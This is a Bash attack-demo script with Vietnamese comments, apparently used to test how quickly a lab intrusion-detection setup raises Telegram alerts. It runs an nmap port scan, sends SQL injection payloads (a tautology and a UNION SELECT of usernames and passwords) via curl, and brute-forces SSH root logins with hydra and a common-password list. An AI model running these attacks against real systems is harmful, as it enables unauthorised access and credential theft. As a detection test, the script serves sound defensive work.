#!/usr/bin/env bash
# Kịch bản tấn công demo (chỉ dùng trong lab của nhóm). Chạy trên máy Attacker (Kali).
# Dùng: ./attack_demo.sh 192.168.56.101
set -u
TARGET="${1:?Cách dùng: $0 <IP_Target>}"
LOG="attack_timestamps.txt"
stamp() { echo "$(date -Iseconds) | $1" | tee -a "$LOG"; }
pause() { echo ">>> $1"; read -r -p "Nhấn Enter để tiếp tục..." _; }

stamp "BAT_DAU demo, target=$TARGET"

pause "KB1: quét cổng (nmap). Nhớ gỡ chặn IP attacker trên Dashboard trước mỗi kịch bản."
stamp "KB1_BEGIN nmap"; nmap -sS -p 22,80 "$TARGET" >/dev/null; stamp "KB1_END"

pause "KB2: SQL Injection vào Nginx"
stamp "KB2_BEGIN sqli"
curl -s -o /dev/null "http://$TARGET/?id=1%27%20OR%20%271%27=%271"
curl -s -o /dev/null "http://$TARGET/?id=1%20UNION%20SELECT%20username,password%20FROM%20users"
stamp "KB2_END"

pause "KB3: SSH brute-force (hydra, user root)"
printf 'admin\n123456\npassword\nroot\ntoor\nqwerty\nletmein\n' > /tmp/pass_demo.txt
stamp "KB3_BEGIN hydra"
hydra -l root -P /tmp/pass_demo.txt -t 4 "ssh://$TARGET" 2>&1 | tail -n 5
stamp "KB3_END"

stamp "KET_THUC demo. Ghi lại thời điểm nhận tin Telegram để tính độ trễ."
